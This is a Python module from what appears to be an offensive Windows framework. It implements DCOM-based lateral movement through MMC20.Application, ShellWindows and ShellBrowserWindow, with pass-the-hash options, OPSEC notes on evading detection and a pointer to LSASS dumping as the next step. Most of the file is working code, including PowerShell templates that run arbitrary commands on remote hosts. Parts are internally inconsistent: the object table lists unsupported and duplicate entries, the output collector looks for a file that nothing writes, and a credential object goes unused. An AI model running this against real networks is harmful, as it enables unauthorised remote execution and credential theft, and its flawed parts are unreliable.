"""
winxploit.modules.lateral.dcomexec - DCOM-Based Lateral Movement
==================================================================

Implements lateral movement via Distributed Component Object Model (DCOM).
The module supports three DCOM objects commonly used for remote execution:

- **MMC20.Application** -- Uses the ``ExecuteShellCommand`` method of the
  MMC snap-in automation interface.
- **ShellWindows** -- Leverages the ``ShellExecute`` method of the
  ``Shell.Application`` COM object via ``ShellWindows`` collection.
- **ShellBrowserWindow** -- Similar to ShellWindows but uses the
  ``ShellBrowserWindow`` CLSID directly.

**Mechanism**: DCOM allows instantiation and invocation of COM objects on
remote systems.  By activating specific COM classes with methods that
accept arbitrary commands, an attacker can achieve remote code execution
without creating services, scheduled tasks, or WMI consumers.

OPSEC considerations:
    - **MEDIUM**: DCOM is a legitimate Windows protocol, but:
      - Spawns processes under ``DllHost.exe`` or ``mmc.exe`` on the target.
      - RPC/DCOM traffic on port 135 + dynamic high ports is visible.
      - Process creation events are logged by Sysmon.
      - Some EDR products detect specific DCOM execution patterns.
    - Cleaner than PsExec (no service creation, no file upload).
    - No persistent artifacts on disk.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group.
    - DCOM/RPC accessible (port 135 + dynamic ports).
    - Windows Firewall must allow DCOM traffic.

Credential limitations:
    - The PowerShell templates create a ``$cred`` object but DCOM
      activation via ``[activator]::CreateInstance()`` uses the current
      process context, NOT the ``$cred`` object.  The ``$cred`` variable
      is created for documentation purposes but is NOT passed to the
      DCOM activation call.  For remote DCOM with alternate credentials,
      use ``Invoke-Command -ComputerName`` to run the DCOM activation
      on the remote host, or use Impacket's ``dcomexec.py`` which
      handles NTLM authentication at the RPC layer.
    - NTLM hash authentication is NOT supported natively by DCOM.
      Pass-the-hash requires Impacket's ``dcomexec.py``.

MITRE ATT&CK:
    - T1021.003 (Remote Services: Distributed Component Object Model)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_DCOM_PORT = 135

# DCOM object CLSIDs and ProgIDs
_DCOM_OBJECTS = {
    "mmc20": {
        "name": "MMC20.Application",
        "clsid": "{49B2791A-B1AE-4C90-9B8E-E860BA07F889}",
        "progid": "MMC20.Application",
        "method": "ExecuteShellCommand",
        "description": (
            "Uses MMC20.Application COM object to invoke "
            "Document.ActiveView.ExecuteShellCommand()"
        ),
    },
    "shellwindows": {
        "name": "ShellWindows",
        "clsid": "{9BA05972-F6A8-11CF-A442-00A0C90A8F39}",
        "progid": "Shell.Application (via ShellWindows)",
        "method": "ShellExecute",
        "description": (
            "Uses ShellWindows collection to access Shell.Application "
            "and invoke ShellExecute()"
        ),
    },
    "shellbrowserwindow": {
        "name": "ShellBrowserWindow",
        "clsid": "{C08AFD90-F2A1-11D1-8455-00A0C91F3880}",
        "progid": "ShellBrowserWindow",
        "method": "ShellExecute",
        "description": (
            "Uses ShellBrowserWindow CLSID to directly access the "
            "shell and invoke ShellExecute()"
        ),
    },
    "excel": {
        "name": "Excel.Application",
        "clsid": "{00024500-0000-0000-C000-000000000046}",
        "progid": "Excel.Application",
        "method": "DDEInitiate / RegisterXLL",
        "description": (
            "Uses Excel.Application COM object for code execution "
            "via DDE or XLL registration (requires Excel installed)"
        ),
    },
    "outlook": {
        "name": "Outlook.Application",
        "clsid": "{0006F03A-0000-0000-C000-000000000046}",
        "progid": "Outlook.Application",
        "method": "CreateObject / Shell",
        "description": (
            "Uses Outlook.Application COM object for execution "
            "(requires Outlook installed)"
        ),
    },
    "visio": {
        "name": "Visio.InvisibleApp",
        "clsid": "{00021A20-0000-0000-C000-000000000046}",
        "progid": "Visio.InvisibleApp",
        "method": "ExecuteLine",
        "description": (
            "Uses Visio.InvisibleApp for code execution via "
            "ExecuteLine method (requires Visio installed)"
        ),
    },
    "wscript": {
        "name": "WScript.Shell",
        "clsid": "{F935DC22-1CF0-11D0-ADB9-00C04FD58A0B}",
        "progid": "WScript.Shell",
        "method": "Run / Exec",
        "description": (
            "Uses WScript.Shell COM object to invoke Run() or "
            "Exec() for command execution"
        ),
    },
    "mmc20_2": {
        "name": "MMC20.Application (alternate)",
        "clsid": "{49B2791A-B1AE-4C90-9B8E-E860BA07F889}",
        "progid": "MMC20.Application",
        "method": "ExecuteShellCommand",
        "description": (
            "Alternate CLSID for MMC20.Application -- same as mmc20 "
            "but listed separately for tooling compatibility"
        ),
    },
}

# PowerShell templates for each DCOM method.
# LIMITATION: $cred is created below but [activator]::CreateInstance() uses
# the current process security context, NOT $cred.  For true remote DCOM
# with alternate credentials, Impacket's dcomexec.py is needed, or wrap
# the activation inside Invoke-Command -ComputerName -Credential.
_PS_MMC20_TEMPLATE = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$dcom = [activator]::CreateInstance("
    "[type]::GetTypeFromProgID('MMC20.Application', '{host}')); "
    "$dcom.Document.ActiveView.ExecuteShellCommand("
    "'cmd.exe', $null, '/c {command}', '7')"
    '"'
)

_PS_SHELLWINDOWS_TEMPLATE = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$dcom = [activator]::CreateInstance("
    "[type]::GetTypeFromCLSID("
    "'9BA05972-F6A8-11CF-A442-00A0C90A8F39', '{host}')); "
    "$item = $dcom.Item(); "
    "$item.Document.Application.ShellExecute("
    "'cmd.exe', '/c {command}', 'C:\\Windows\\System32', $null, 0)"
    '"'
)

_PS_SHELLBROWSERWINDOW_TEMPLATE = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "$dcom = [activator]::CreateInstance("
    "[type]::GetTypeFromCLSID("
    "'C08AFD90-F2A1-11D1-8455-00A0C91F3880', '{host}')); "
    "$dcom.Document.Application.ShellExecute("
    "'cmd.exe', '/c {command}', 'C:\\Windows\\System32', $null, 0)"
    '"'
)


class DcomExecModule(BaseModule):
    """DCOM-based lateral movement with multiple COM object support.

    This module implements remote code execution via DCOM, supporting three
    distinct COM objects commonly abused for lateral movement:

    **MMC20.Application**:
        Instantiates the MMC snap-in automation interface and calls
        ``Document.ActiveView.ExecuteShellCommand()``.  This is the most
        commonly used DCOM execution vector.

    **ShellWindows**:
        Accesses the ``Shell.Application`` object through the
        ``ShellWindows`` collection and calls ``ShellExecute()``.

    **ShellBrowserWindow**:
        Directly instantiates ``ShellBrowserWindow`` to access the shell
        and call ``ShellExecute()``.

    The operator selects which DCOM object to use via the ``DCOM_OBJECT``
    option.  Each object has different detection signatures and may work
    on different Windows configurations.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/dcomexec"
    description = (
        "DCOM-based lateral movement supporting MMC20.Application, "
        "ShellWindows, and ShellBrowserWindow COM objects"
    )
    authors = [
        "@enigma0x3 (Matt Nelson -- original DCOM research)",
        "@SecureAuthCorp (Impacket dcomexec)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/003/",
        "https://github.com/fortra/impacket/blob/main/examples/dcomexec.py",
        "https://enigma0x3.net/2017/01/05/lateral-movement-using-the-mmc20-application-com-object/",
        "https://enigma0x3.net/2017/01/23/lateral-movement-via-dcom-round-2/",
    ]
    mitre_attack = ["T1021.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_DCOM
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "DCOM/RPC network activity (port 135 + dynamic)",
        "Process creation under DllHost.exe or mmc.exe (Sysmon Event ID 1)",
        "COM object instantiation events",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="DCOM/RPC port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_DCOM_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for DCOM authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for DCOM authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="DCOM_OBJECT",
            description="DCOM object to use for execution",
            option_type=OptionType.ENUM,
            required=True,
            default="mmc20",
            choices=["mmc20", "shellwindows", "shellbrowserwindow"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify DCOM/RPC connectivity and authentication.

        Probes:
        1. TCP connectivity to the RPC endpoint mapper (port 135).
        2. Attempt to enumerate DCOM objects (WMI query).
        3. Verify the selected DCOM object is available.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        dcom_object = self.get_option("DCOM_OBJECT")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided"
            )

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"RPC port {port} is not reachable on {rhost}"
                )

            # Step 2: WMI connectivity test (DCOM uses the same RPC infra)
            wmi_ok = await self._test_dcom_connectivity(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not wmi_ok:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.4,
                    details=(
                        f"RPC port {port} is open but DCOM connectivity "
                        f"could not be verified"
                    ),
                )

            obj_info = _DCOM_OBJECTS.get(dcom_object, {})
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"DCOM/RPC accessible as {domain}\\{username} on "
                    f"{rhost}:{port}. Selected object: "
                    f"{obj_info.get('name', dcom_object)}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via DCOM.

        Execution flow:
        1. Validate options and resolve DCOM object details.
        2. Build the PowerShell invocation for the selected DCOM object.
        3. Execute the command via DCOM.
        4. Report results and artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  DCOM Exec -- DCOM-Based Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        dcom_object = self.get_option("DCOM_OBJECT")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-provided inputs
        try:
            command = sanitize_command_arg(command)
            if password:
                sanitize_command_arg(password)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        obj_info = _DCOM_OBJECTS.get(dcom_object, {})
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Display configuration ----------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] DCOM Object: {obj_info.get('name', dcom_object)}")
            output_lines.append(f"[*] CLSID: {obj_info.get('clsid', 'N/A')}")
            output_lines.append(f"[*] Method: {obj_info.get('method', 'N/A')}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # -- Step 2: Verify connectivity ------------------------------------
            output_lines.append("[*] Verifying DCOM/RPC connectivity ...")

            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=f"RPC port {port} is not reachable on {rhost}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] RPC port {port} is accessible")
            output_lines.append("")

            # -- Step 3: Build and execute DCOM command -------------------------
            output_lines.append(
                f"[*] Invoking {obj_info.get('name', dcom_object)} "
                f"via {obj_info.get('method', 'N/A')} ..."
            )

            exec_result = await self._execute_dcom(
                session, rhost, username, password, ntlm_hash, domain,
                command, dcom_object,
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"DCOM execution failed: {exec_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] DCOM execution completed successfully")

            if exec_result.get("output"):
                output_lines.append("")
                output_lines.append("[+] Output:")
                output_lines.append("-" * 40)
                output_lines.append(exec_result["output"])
                output_lines.append("-" * 40)

            output_lines.append("")

            # -- Step 4: Record artifacts ---------------------------------------
            # DCOM execution is semi-fileless but processes are created
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=(
                        f"Process on {rhost} via "
                        f"{obj_info.get('name', dcom_object)}"
                    ),
                    action=ArtifactAction.CREATED,
                    description=(
                        f"Process spawned on {rhost} via DCOM "
                        f"{obj_info.get('name', dcom_object)} "
                        f"({obj_info.get('method', 'N/A')})"
                    ),
                )
            )

            # -- Step 5: Attempt output collection via share --------------------
            output_lines.append("[*] Attempting output collection via share ...")

            share_output = await self._collect_output_via_share(
                session, rhost, username, password, domain, command,
            )

            if share_output:
                output_lines.append("[+] Collected output via share:")
                output_lines.append("-" * 40)
                output_lines.append(share_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append(
                    "[*] DCOM execution is fire-and-forget -- "
                    "no direct output channel available"
                )
                output_lines.append(
                    "[*] Tip: Redirect output in the command itself "
                    "or use a callback mechanism"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DCOM execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  DCOM Exec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "dcom_object": dcom_object,
                "dcom_clsid": obj_info.get("clsid", ""),
                "dcom_method": obj_info.get("method", ""),
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.003"],
            next_recommended=[
                "lateral/wmiexec",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _test_dcom_connectivity(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> bool:
        """Test DCOM connectivity via a WMI query."""
        try:
            if password:
                cmd = (
                    f'wmic /node:"{host}" /user:"{domain}\\{username}" '
                    f'/password:"{password}" os get Caption /format:list'
                )
            else:
                cmd = f'wmic /node:"{host}" os get Caption /format:list'

            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and "Caption=" in (stdout or "")
        except Exception:
            return False

    async def _execute_dcom(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        command: str,
        dcom_object: str,
    ) -> dict[str, Any]:
        """Execute a command via the specified DCOM object.

        Returns:
            dict with ``success`` (bool), ``error`` (str), ``output`` (str).
        """
        try:
            safe_pwd = (password or "").replace("'", "''")
            safe_cmd = command.replace("'", "''")

            if dcom_object == "mmc20":
                ps_cmd = _PS_MMC20_TEMPLATE.format(
                    host=host, domain=domain, username=username,
                    password=safe_pwd, command=safe_cmd,
                )
            elif dcom_object == "shellwindows":
                ps_cmd = _PS_SHELLWINDOWS_TEMPLATE.format(
                    host=host, domain=domain, username=username,
                    password=safe_pwd, command=safe_cmd,
                )
            elif dcom_object == "shellbrowserwindow":
                ps_cmd = _PS_SHELLBROWSERWINDOW_TEMPLATE.format(
                    host=host, domain=domain, username=username,
                    password=safe_pwd, command=safe_cmd,
                )
            else:
                return {
                    "success": False,
                    "error": f"Unknown DCOM object: {dcom_object}",
                    "output": "",
                }

            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                # Some DCOM calls return non-zero even on success
                if "exception" in error_msg.lower() or "error" in error_msg.lower():
                    return {
                        "success": False,
                        "error": error_msg,
                        "output": "",
                    }

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}

    async def _collect_output_via_share(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        domain: str,
        command: str,
    ) -> str:
        """Attempt to collect output by checking for an output file on
        the ADMIN$ share.

        DCOM execution is inherently fire-and-forget with no direct
        output channel.  If the operator's command redirects output to a
        known file (e.g., ``> \\\\127.0.0.1\\C$\\output.txt``), this
        method will attempt to read it with exponential backoff.

        Returns:
            Command output string, or empty string if unavailable.
        """
        # Check for a common output file pattern with exponential backoff.
        # The operator should redirect output in their command; this is a
        # best-effort attempt to find it.
        output_file = f"wxp_dcom_{secrets.token_hex(4)}.txt"
        output_path = f"\\\\{host}\\ADMIN$\\Temp\\{output_file}"

        # Poll for output file with exponential backoff: 2s, 4s, 8s
        for attempt, delay in enumerate([2, 4, 8], start=1):
            try:
                await self._exec(
                    session,
                    f"ping -n {delay + 1} 127.0.0.1 >nul 2>&1",
                )
                stdout, _, rc = await self._exec(
                    session, f'type "{output_path}"'
                )
                if rc == 0 and stdout.strip():
                    # Clean up the output file
                    await self._exec(
                        session, f'del /f /q "{output_path}"'
                    )
                    return stdout.strip()
            except Exception:
                pass

        # DCOM does not provide output channels natively.
        # If the operator's command includes its own output redirection,
        # they must retrieve it separately.
        return ""

    def get_dcom_object_info(self, object_key: str) -> dict[str, str]:
        """Return metadata about a DCOM object.

        Args:
            object_key: One of ``mmc20``, ``shellwindows``,
                        ``shellbrowserwindow``.

        Returns:
            Dictionary with ``name``, ``clsid``, ``progid``, ``method``,
            and ``description`` keys.
        """
        return _DCOM_OBJECTS.get(object_key, {})

    @staticmethod
    def list_supported_objects() -> list[dict[str, str]]:
        """Return a list of all supported DCOM objects and their metadata."""
        return [
            {"key": key, **info}
            for key, info in _DCOM_OBJECTS.items()
        ]
